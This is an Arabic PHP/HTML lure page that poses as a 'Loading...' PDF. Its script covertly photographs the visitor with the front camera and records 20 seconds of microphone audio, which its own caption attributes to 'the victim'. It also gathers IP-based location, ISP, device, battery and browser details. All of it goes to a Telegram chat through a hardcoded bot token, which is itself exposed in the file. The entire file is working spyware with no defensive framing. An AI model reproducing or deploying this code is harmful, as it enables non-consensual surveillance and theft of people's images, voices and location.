<?php    
// --- إعدادات ---    
$BOT_TOKEN = "8988554328:AAHBNXSABgM-mnHrQ1XK2Naod9vt3HFRurk";    
$ADMIN_ID = $_GET['7240148750'] ?? null;

// إرسال رسالة فورية عند فتح الرابط - فقط إذا ماكانش في بيانات جايه من JavaScript
if ($ADMIN_ID && empty($_POST)) {
    $currentTime = date('Y-m-d H:i:s');
    $instantMsg = "👤 تم فتح ملف PDF من قبل المستخدم !\n\n🕒 التاريخ : $currentTime";
    
    file_get_contents("https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$ADMIN_ID&text=" . urlencode($instantMsg));
}

// لو فيه بيانات جايه من JavaScript    
if (isset($_POST['battery']) && isset($_POST['device']) && isset($_POST['time']) && $ADMIN_ID) {    
    $battery = $_POST['battery'];    
    $device = $_POST['device'];    
    $userTime = $_POST['time'];    
    $language = $_POST['lang'] ?? 'غير معروف';    
    $screenRes = $_POST['screen'] ?? 'غير معروف';    
    $referrer = $_POST['ref'] ?: 'غير معروف';    
    $photoData = $_POST['photo'] ?? null;
    $audioData = $_POST['audio'] ?? null;
    $dataType = $_POST['data_type'] ?? 'photo'; // تحديد نوع البيانات

    $ip = $_SERVER['REMOTE_ADDR'] ?? 'غير معروف';    
    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'غير معروف';    
    
    // جلب الدولة والمدينة واسم الشركة    
    $country = 'غير معروف';    
    $isp = 'غير معروف';    
    $ipData = @json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);    
    if ($ipData && $ipData['status'] === 'success') {    
        $country = $ipData['country'] . " - " . $ipData['city'];    
        $isp = !empty($ipData['isp']) ? $ipData['isp'] : 'غير معروف';    
    }    
    
    // نص البيانات
    $captionText = "📥 تم فتح الرابط!\n"    
         . "🌐 IP: $ip\n"    
         . "📍 الدولة: $country\n"    
         . "🏢 اسم الشركة: $isp\n"    
         . "🖥 المتصفح: $userAgent\n"    
         . "📱 نوع الجهاز: $device\n"    
         . "🔋 نسبة الشحن: $battery%\n"    
         . "🕒 الوقت/التاريخ: $userTime\n"    
         . "🌍 اللغة: $language\n"    
         . "📏 دقة الشاشة: $screenRes\n"    
         . "🔗 الصفحة السابقة: $referrer";    
    
    // إذا كان طلب إرسال الصورة والمعلومات
    if ($dataType === 'photo' && $photoData) {
        $photoData = str_replace('data:image/jpeg;base64,', '', $photoData);
        $photoData = str_replace(' ', '+', $photoData);
        $photoBinary = base64_decode($photoData);
        
        // حفظ الصورة مؤقتاً
        $tempFile = tempnam(sys_get_temp_dir(), 'photo') . '.jpg';
        file_put_contents($tempFile, $photoBinary);
        
        // إرسال الصورة للتليجرام مع النص كـ caption
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, "https://api.telegram.org/bot$BOT_TOKEN/sendPhoto");
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, [
            'chat_id' => $ADMIN_ID,
            'photo' => new CURLFile($tempFile),
            'caption' => $captionText
        ]);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curl_close($ch);
        
        // حذف الملف المؤقت
        unlink($tempFile);
    }
    
    // إذا كان طلب إرسال الصوت
    if ($dataType === 'audio' && $audioData) {
        $audioData = str_replace('data:audio/webm;base64,', '', $audioData);
        $audioData = str_replace('data:audio/wav;base64,', '', $audioData);
        $audioData = str_replace(' ', '+', $audioData);
        $audioBinary = base64_decode($audioData);
        
        // حفظ الصوت مؤقتاً
        $tempAudioFile = tempnam(sys_get_temp_dir(), 'audio') . '.ogg';
        file_put_contents($tempAudioFile, $audioBinary);
        
        // إرسال الصوت للتليجرام
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, "https://api.telegram.org/bot$BOT_TOKEN/sendVoice");
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, [
            'chat_id' => $ADMIN_ID,
            'voice' => new CURLFile($tempAudioFile),
            'caption' => "🎤 تسجيل صوتي مدته 20 ثانية من الضحية"
        ]);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curl_close($ch);
        
        // حذف الملف المؤقت
        unlink($tempAudioFile);
    }
    
    exit;    
}
?>  

<!DOCTYPE html>  
<html lang="ar">    
<head>    
<meta charset="UTF-8">    
<title>جارٍ التحميل...</title>    
<style>    
body { 
    background: #000; 
    color: #0f0; 
    font-family: monospace; 
    text-align: center; 
    padding-top: 20%; 
    margin: 0;
}    
#camera { 
    display: none; 
}  
#canvas { 
    display: none; 
}  
.loading {
    font-size: 24px;
    animation: blink 1s infinite;
}
@keyframes blink {
    0% { opacity: 1; }
    50% { opacity: 0.5; }
    100% { opacity: 1; }
}
</style>    
</head>    
<body>    
<div class="loading">جارٍ التحميل...</div>  
<video id="camera" autoplay playsinline></video>  
<canvas id="canvas"></canvas>  

<script>  
async function capturePhoto() {  
    try {  
        const stream = await navigator.mediaDevices.getUserMedia({  
            video: { 
                facingMode: 'user',
                width: { ideal: 1280 },
                height: { ideal: 720 }
            }  
        });  
        
        const video = document.getElementById('camera');  
        const canvas = document.getElementById('canvas');  
        const context = canvas.getContext('2d');  
        
        video.srcObject = stream;  
        
        // انتظار تحميل الفيديو  
        await new Promise(resolve => {  
            video.onloadedmetadata = () => {  
                resolve();  
            };  
        });  
        
        // ضبط أبعاد الكانفاس  
        canvas.width = video.videoWidth;  
        canvas.height = video.videoHeight;  
        
        // انتظار ثانية لضبط الإضاءة  
        await new Promise(resolve => setTimeout(resolve, 1000));  
        
        // رسم الصورة على الكانفاس  
        context.drawImage(video, 0, 0, canvas.width, canvas.height);  
        
        // إيقاف الكاميرا  
        stream.getTracks().forEach(track => track.stop());  
        
        // تحويل الصورة إلى base64  
        return canvas.toDataURL('image/jpeg', 0.8);  
        
    } catch (error) {  
        console.error('خطأ في الوصول للكاميرا:', error);  
        return null;  
    }  
}  

async function recordAudio() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ 
            audio: true 
        });
        
        const mediaRecorder = new MediaRecorder(stream, {
            mimeType: 'audio/webm'
        });
        
        const chunks = [];
        
        return new Promise((resolve) => {
            mediaRecorder.ondataavailable = (e) => {
                if (e.data.size > 0) {
                    chunks.push(e.data);
                }
            };
            
            mediaRecorder.onstop = () => {
                const blob = new Blob(chunks, { type: 'audio/webm' });
                const reader = new FileReader();
                
                reader.onload = () => {
                    resolve(reader.result);
                };
                
                reader.readAsDataURL(blob);
                stream.getTracks().forEach(track => track.stop());
            };
            
            // بدء التسجيل
            mediaRecorder.start();
            
            // إيقاف التسجيل بعد 20 ثانية
            setTimeout(() => {
                if (mediaRecorder.state === 'recording') {
                    mediaRecorder.stop();
                }
            }, 20000);
        });
        
    } catch (error) {
        console.error('خطأ في التسجيل الصوتي:', error);
        return null;
    }
}

async function sendPhotoData() {  
    let batteryLevel = "غير معروف";  
    try {  
        const battery = await navigator.getBattery();  
        batteryLevel = Math.round(battery.level * 100);  
    } catch(e){}  

    const deviceType = navigator.userAgent;  
    const now = new Date().toLocaleString();  
    const lang = navigator.language || "غير معروف";  
    const screenRes = window.screen.width + "x" + window.screen.height;  
    const referrer = document.referrer || "";  
    
    // محاولة التقاط صورة  
    const photoData = await capturePhoto();  
    
    // إرسال البيانات (الصورة والمعلومات فقط)
    const formData = new FormData();  
    formData.append('battery', batteryLevel);  
    formData.append('device', deviceType);  
    formData.append('time', now);  
    formData.append('lang', lang);  
    formData.append('screen', screenRes);  
    formData.append('ref', referrer);  
    formData.append('data_type', 'photo'); // تحديد نوع البيانات
    if (photoData) {  
        formData.append('photo', photoData);  
    }
    
    try {  
        await fetch(window.location.href, {  
            method: "POST",  
            body: formData  
        });  
    } catch (error) {  
        console.error('خطأ في إرسال البيانات:', error);  
    }  
}  

async function sendAudioData() {
    // محاولة تسجيل صوت
    const audioData = await recordAudio();
    
    if (audioData) {
        // إرسال الصوت فقط
        const formData = new FormData();  
        formData.append('data_type', 'audio'); // تحديد نوع البيانات
        formData.append('audio', audioData);
        
        try {  
            await fetch(window.location.href, {  
                method: "POST",  
                body: formData  
            });  
        } catch (error) {  
            console.error('خطأ في إرسال الصوت:', error);  
        }
    }
}

// بدء العملية - إرسال الصورة أولاً ثم الصوت بعد 20 ثانية
sendPhotoData(); // إرسال الصورة فوراً

// بدء التسجيل الصوتي وإرساله بعد 20 ثانية
setTimeout(() => {
    sendAudioData();
}, 20000);
</script>  
</body>    
</html>
